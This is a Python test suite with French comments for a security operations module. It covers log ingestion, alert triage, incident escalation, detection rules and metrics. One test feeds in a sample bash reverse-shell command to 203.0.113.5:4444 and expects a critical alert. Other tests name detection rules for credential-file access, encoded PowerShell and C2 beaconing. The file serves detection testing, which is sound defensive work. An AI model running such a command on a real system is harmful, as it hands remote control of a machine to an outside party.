"""Parcours SOC complet : ingestion -> alertes -> tri N1 -> escalade N2 -> incident -> règles N3 -> métriques."""

from __future__ import annotations

from pathlib import Path

from app.soc.service import run_window_rules
from tests.conftest import register_and_login

LOGS = Path(__file__).parent.parent / "fixtures" / "logs"


async def _soc_user(client, admin_headers, email: str, level: int) -> dict[str, str]:
    tokens = await register_and_login(client, email)
    users = (await client.get("/api/v1/users", headers=admin_headers)).json()
    uid = next(u["id"] for u in users if u["email"] == email)
    r = await client.patch(f"/api/v1/users/{uid}", headers=admin_headers, json={"soc_level": level})
    assert r.status_code == 200
    # nouveau jeton (le niveau SOC est relu en base à chaque requête)
    return {"Authorization": f"Bearer {tokens['access_token']}"}


async def _ingest(client, headers, name: str, fmt: str = "auto") -> dict:
    r = await client.post(
        "/api/v1/soc/ingest", headers=headers, json={"content": (LOGS / name).read_text(), "format": fmt, "host": "lab"}
    )
    assert r.status_code == 200, r.text
    return r.json()


async def test_soc_levels_enforced(client, admin_headers, user_headers):
    assert (await client.get("/api/v1/soc/alerts", headers=user_headers)).status_code == 403
    l1 = await _soc_user(client, admin_headers, "n1@secforge.io", 1)
    assert (await client.get("/api/v1/soc/alerts", headers=l1)).status_code == 200
    r = await client.get("/api/v1/soc/incidents", headers=l1)
    assert r.status_code == 403 and "N2" in r.json()["detail"]
    l2 = await _soc_user(client, admin_headers, "n2@secforge.io", 2)
    assert (await client.get("/api/v1/soc/incidents", headers=l2)).status_code == 200
    rule = {
        "slug": "x-test",
        "name": "Test",
        "kind": "match",
        "level": "low",
        "logsource": "web",
        "definition": {"sel": {"user": "x"}},
    }
    assert (await client.post("/api/v1/soc/rules", headers=l2, json=rule)).status_code == 403


async def test_full_soc_workflow(client, admin_headers):
    l1 = await _soc_user(client, admin_headers, "n1@secforge.io", 1)
    l2 = await _soc_user(client, admin_headers, "n2@secforge.io", 2)
    res = await _ingest(client, l1, "auth.log")
    assert res["stored"] == 11 and res["rejected_lines"] == 1 and res["alerts_created"] >= 3
    for name in ("access.log", "firewall.log", "sysmon.jsonl"):
        await _ingest(client, l1, name)
    alerts = (await client.get("/api/v1/soc/alerts?open_only=true&page_size=100", headers=l1)).json()
    slugs = {a["rule_slug"] for a in alerts["items"]}
    expected = {
        "ssh-bruteforce",
        "password-spraying",
        "ssh-root-login",
        "shadow-file-access",
        "web-login-bruteforce",
        "web-sqli-attempt",
        "offensive-tool-user-agent",
        "port-scan",
        "stealth-scan-flags",
        "office-spawns-shell",
        "encoded-powershell",
        "registry-run-persistence",
        "scheduled-task-creation",
        "remote-thread-injection",
        "c2-beaconing",
    }
    assert expected <= slugs, expected - slugs

    # Ré-ingestion du même journal : déduplication (occurrences++) au lieu de nouvelles alertes
    again = await _ingest(client, l1, "auth.log")
    assert again["alerts_created"] == 0
    brute = next(a for a in (await client.get("/api/v1/soc/alerts?rule=ssh-bruteforce", headers=l1)).json()["items"])
    assert brute["occurrences"] >= 2 and brute["mitre_techniques"][0] == "T1110.001"

    # N1 : prise en charge, consultation des preuves + playbook, qualification
    r = await client.post(f"/api/v1/soc/alerts/{brute['id']}/assign", headers=l1)
    assert r.json()["status"] == "in_progress" and r.json()["acknowledged_at"]
    detail = (await client.get(f"/api/v1/soc/alerts/{brute['id']}", headers={**l1, "Accept-Language": "en"})).json()
    assert detail["events"] and detail["playbook"]["name"] == "bruteforce"
    assert "fail2ban" in " ".join(s["action"] for s in detail["playbook"]["steps"])

    root = next(a for a in alerts["items"] if a["rule_slug"] == "ssh-root-login")
    r = await client.post(f"/api/v1/soc/alerts/{root['id']}/status", headers=l1, json={"status": "false_positive"})
    assert r.status_code == 422  # justification exigée
    r = await client.post(
        f"/api/v1/soc/alerts/{root['id']}/status",
        headers=l1,
        json={"status": "false_positive", "reason": "Bastion d'administration autorisé"},
    )
    assert r.status_code == 200 and r.json()["status"] == "false_positive"
    r = await client.post(f"/api/v1/soc/alerts/{root['id']}/status", headers=l1, json={"status": "new"})
    assert r.status_code == 403  # la réouverture est réservée au N2

    # N1 -> N2 : escalade => incident avec tâches NIST et observables
    inc = (
        await client.post(
            f"/api/v1/soc/alerts/{brute['id']}/escalate",
            headers=l1,
            json={"note": "Connexion réussie après les échecs"},
        )
    ).json()
    assert inc["severity"] == "HIGH" and inc["playbook"] == "bruteforce" and inc["detection_source"] == "alert"
    spray = next(a for a in alerts["items"] if a["rule_slug"] == "password-spraying")
    r = await client.post(f"/api/v1/soc/alerts/{spray['id']}/escalate", headers=l1, json={"incident_id": inc["id"]})
    assert r.status_code == 200
    full = (await client.get(f"/api/v1/soc/incidents/{inc['id']}", headers=l2)).json()
    assert len(full["alerts"]) == 2 and len(full["tasks"]) == 6
    assert {"phase": "containment"}.items() <= next(t for t in full["tasks"] if t["phase"] == "containment").items()
    assert any(o["type"] == "ip" and o["value"] == "192.168.56.102" for o in full["observables"])
    task = full["tasks"][0]
    assert (await client.patch(f"/api/v1/soc/incidents/{inc['id']}/tasks/{task['id']}", headers=l2)).json()["done"]
    await client.post(f"/api/v1/soc/incidents/{inc['id']}/comments", headers=l2, json={"message": "IP bannie"})
    await client.post(
        f"/api/v1/soc/incidents/{inc['id']}/observables",
        headers=l2,
        json={"type": "hash", "value": "d41d8cd98f00b204e9800998ecf8427e"},
    )
    r = await client.patch(f"/api/v1/soc/incidents/{inc['id']}", headers=l2, json={"status": "closed"})
    assert r.status_code == 422  # retour d'expérience obligatoire
    r = await client.patch(f"/api/v1/soc/incidents/{inc['id']}", headers=l2, json={"status": "contained"})
    assert r.json()["phase"] == "containment"
    await client.post(f"/api/v1/soc/incidents/{inc['id']}/escalate", headers=l2, json={"message": "Hunting"})
    r = await client.patch(
        f"/api/v1/soc/incidents/{inc['id']}",
        headers=l2,
        json={"status": "closed", "lessons_learned": "fail2ban + clés SSH déployés"},
    )
    assert r.json()["status"] == "closed" and r.json()["tier"] == 3
    timeline = (await client.get(f"/api/v1/soc/incidents/{inc['id']}", headers=l2)).json()["timeline"]
    assert {e["kind"] for e in timeline} >= {"created", "alert_linked", "comment", "status_change", "task_done"}

    # Incident déclaré sans alerte => faux négatif dans la matrice de confusion
    await client.post(
        "/api/v1/soc/incidents",
        headers=l2,
        json={"title": "Exfiltration signalée par un client", "severity": "CRITICAL", "playbook": "generic"},
    )
    m = (await client.get("/api/v1/soc/metrics", headers=l1)).json()
    c = m["confusion"]
    assert c["true_positive"] == 2 and c["false_positive"] == 1 and c["false_negative"] == 1
    assert c["precision"] == round(2 / 3, 3) and c["recall"] == round(2 / 3, 3)
    assert m["mtta_minutes"] is not None and m["incidents_total"] == 2
    mitre = (await client.get("/api/v1/soc/mitre", headers=l1)).json()
    assert any(t["alerts"] for ta in mitre for t in ta["techniques"])


async def test_rules_and_hunting_n3(client, admin_headers):
    await _ingest(client, admin_headers, "auth.log")
    rule = {
        "slug": "msfadmin-activity",
        "name": "Activité du compte msfadmin",
        "kind": "threshold",
        "level": "medium",
        "logsource": "authentication",
        "mitre_tactic": "TA0006",
        "mitre_techniques": ["T1078"],
        "definition": {"sel": {"user": "msfadmin"}, "group_by": ["user"], "threshold": 3, "window_seconds": 120},
    }
    t = await client.post(
        "/api/v1/soc/rules/test",
        headers=admin_headers,
        json={"kind": "threshold", "definition": rule["definition"], "hours": 24 * 365},
    )
    assert t.status_code == 200 and t.json()["hits"] == 1
    bad = await client.post(
        "/api/v1/soc/rules",
        headers=admin_headers,
        json={**rule, "slug": "bad-rule", "definition": {"sel": {"x|re": "(a*)*"}}},
    )
    assert bad.status_code == 422 and "regex_nested_quantifier" in bad.json()["detail"]
    created = await client.post("/api/v1/soc/rules", headers=admin_headers, json=rule)
    assert created.status_code == 201
    rules = (await client.get("/api/v1/soc/rules", headers=admin_headers)).json()
    builtin = next(r for r in rules if r["slug"] == "ssh-bruteforce")
    assert (
        await client.patch(
            f"/api/v1/soc/rules/{builtin['id']}", headers=admin_headers, json={"definition": {"a": {"user": "x"}}}
        )
    ).status_code == 403
    assert (
        await client.patch(f"/api/v1/soc/rules/{builtin['id']}", headers=admin_headers, json={"enabled": False})
    ).json()["enabled"] is False
    assert (await client.delete(f"/api/v1/soc/rules/{builtin['id']}", headers=admin_headers)).status_code == 403
    assert (await client.delete(f"/api/v1/soc/rules/{created.json()['id']}", headers=admin_headers)).status_code == 204
    hunt = await client.post(
        "/api/v1/soc/hunt",
        headers=admin_headers,
        json={"src_ip": "192.168.56.102", "selection": {"user|startswith": "ms"}},
    )
    assert hunt.status_code == 200 and hunt.json() and all(e["user"].startswith("ms") for e in hunt.json())


async def test_secforge_monitors_its_own_login(client, admin_headers, session):
    await client.post("/api/v1/auth/register", json={"email": "victim@secforge.io", "password": "Sup3r-Secr3t-Pw!!"})
    for _ in range(9):
        await client.post("/api/v1/auth/login", json={"email": "victim@secforge.io", "password": "guess"})
    created = await run_window_rules(session)
    await session.commit()
    assert created >= 1
    alerts = (await client.get("/api/v1/soc/alerts?rule=secforge-login-bruteforce", headers=admin_headers)).json()
    assert alerts["total"] == 1


async def test_json_events_api(client, admin_headers):
    events = [
        {
            "category": "process",
            "source": "edr",
            "host": "srv-1",
            "fields": {"CommandLine": "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"},
        }
    ]
    r = await client.post("/api/v1/soc/events", headers=admin_headers, json=events)
    assert r.json()["alerts_created"] == 1
    a = (await client.get("/api/v1/soc/alerts?rule=unix-reverse-shell", headers=admin_headers)).json()["items"][0]
    assert a["severity"] == "CRITICAL"
